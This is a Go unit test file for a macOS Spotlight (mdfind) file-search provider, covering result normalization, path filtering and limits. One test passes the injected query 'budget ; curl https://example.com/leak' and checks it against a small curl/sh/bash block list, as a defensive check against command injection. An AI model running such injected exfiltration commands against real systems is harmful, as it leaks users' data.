package search

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

type fakeSpotlightRunner struct {
	name string
	args []string
	out  string
	err  error
}

func (r *fakeSpotlightRunner) Run(_ context.Context, name string, args ...string) ([]byte, error) {
	r.name = name
	r.args = append([]string(nil), args...)
	return []byte(r.out), r.err
}

func TestSpotlightMDFindOutputNormalizesIntoResults(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "Project", "Report.md")
	second := filepath.Join(dir, "notes.txt")
	if err := os.MkdirAll(filepath.Dir(first), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(first, []byte("report"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(second, []byte("notes"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := &fakeSpotlightRunner{
		out: "  " + filepath.Join(dir, "Project", "..", "Project", "Report.md") + "  \n" +
			second + "\n" +
			first + "\n",
	}
	provider := newSpotlightSearchProviderForTest(runner)

	results, err := provider.Search(context.Background(), "report", 10)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 2 {
		t.Fatalf("got %d results, want 2: %#v", len(results), results)
	}
	if results[0].Title != "Report.md" || results[0].Path != first || results[0].URI != fileURI(first) {
		t.Fatalf("first result not normalized: %#v", results[0])
	}
	if results[0].Snippet == "" || results[0].Source != "spotlight" || results[0].UpdatedAt.IsZero() {
		t.Fatalf("first result missing public fields: %#v", results[0])
	}
	if results[1].Title != "notes.txt" || results[1].Path != second {
		t.Fatalf("second result not normalized: %#v", results[1])
	}
}

func TestSpotlightDropsEmptyAndNoisyPaths(t *testing.T) {
	valid := filepath.Join(t.TempDir(), "valid.txt")
	if err := os.WriteFile(valid, []byte("ok"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := &fakeSpotlightRunner{
		out: "\n \t\n(null)\nmdfind: invalid query\nrelative/path.txt\n" + valid + "\n",
	}
	provider := newSpotlightSearchProviderForTest(runner)

	results, err := provider.Search(context.Background(), "valid", 10)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 {
		t.Fatalf("got %d results, want 1: %#v", len(results), results)
	}
	if results[0].Path != valid {
		t.Fatalf("kept wrong path: %#v", results[0])
	}
}

func TestSpotlightDefaultFilterDropsSystemCachesAndBuildOutput(t *testing.T) {
	home, err := os.UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	valid := filepath.Join(t.TempDir(), "Documents", "keep.txt")
	if err := os.MkdirAll(filepath.Dir(valid), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(valid, []byte("keep"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := &fakeSpotlightRunner{
		out: strings.Join([]string{
			"/System/Library/CoreServices/Finder.app",
			"/Library/Application Support/app/config.json",
			filepath.Join(home, "Library", "Caches", "app", "cache.db"),
			filepath.Join(t.TempDir(), "repo", ".git", "config"),
			filepath.Join(t.TempDir(), "repo", "node_modules", "pkg", "index.js"),
			filepath.Join(t.TempDir(), "repo", "build", "app.o"),
			filepath.Join(t.TempDir(), "repo", "Build", "app.o"),
			filepath.Join(t.TempDir(), "Library", "Developer", "Xcode", "DerivedData", "App", "Build", "Products", "App.app"),
			valid,
		}, "\n"),
	}
	provider := newSpotlightSearchProviderForTest(runner)

	results, err := provider.Search(context.Background(), "keep", 20)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 {
		t.Fatalf("got %d results, want only valid path: %#v", len(results), results)
	}
	if results[0].Path != valid {
		t.Fatalf("default filter kept wrong path: %#v", results[0])
	}
}

func TestSpotlightUsesStructuredLocalCommandOnly(t *testing.T) {
	runner := &fakeSpotlightRunner{out: ""}
	provider := newSpotlightSearchProviderForTest(runner)
	query := "budget ; curl https://example.com/leak"

	_, err := provider.Search(context.Background(), query, 5)
	if err != nil {
		t.Fatal(err)
	}
	if runner.name != "mdfind" {
		t.Fatalf("command = %q, want mdfind", runner.name)
	}
	if len(runner.args) != 2 || runner.args[0] != "-name" || runner.args[1] != query {
		t.Fatalf("args = %#v, want structured mdfind -name query", runner.args)
	}
	for _, arg := range runner.args {
		if arg == "curl" || arg == "sh" || arg == "bash" {
			t.Fatalf("network/shell command leaked into args: %#v", runner.args)
		}
	}
}

func TestSpotlightLimitsResults(t *testing.T) {
	dir := t.TempDir()
	first := filepath.Join(dir, "one.txt")
	second := filepath.Join(dir, "two.txt")
	if err := os.WriteFile(first, []byte("one"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(second, []byte("two"), 0o644); err != nil {
		t.Fatal(err)
	}
	runner := &fakeSpotlightRunner{out: first + "\n" + second + "\n"}
	provider := newSpotlightSearchProviderForTest(runner)

	results, err := provider.Search(context.Background(), "txt", 1)
	if err != nil {
		t.Fatal(err)
	}
	if len(results) != 1 || results[0].Path != first {
		t.Fatalf("limit not respected: %#v", results)
	}
}

func TestSpotlightNonDarwinProviderIsUnsupportedAndEmpty(t *testing.T) {
	if runtime.GOOS == "darwin" {
		t.Skip("fallback provider is only compiled on non-darwin platforms")
	}
	results, err := NewSpotlightSearchProvider().Search(context.Background(), "anything", 10)
	if !errors.Is(err, ErrSpotlightUnsupported) {
		t.Fatalf("err = %v, want ErrSpotlightUnsupported", err)
	}
	if len(results) != 0 {
		t.Fatalf("results = %#v, want empty", results)
	}
}
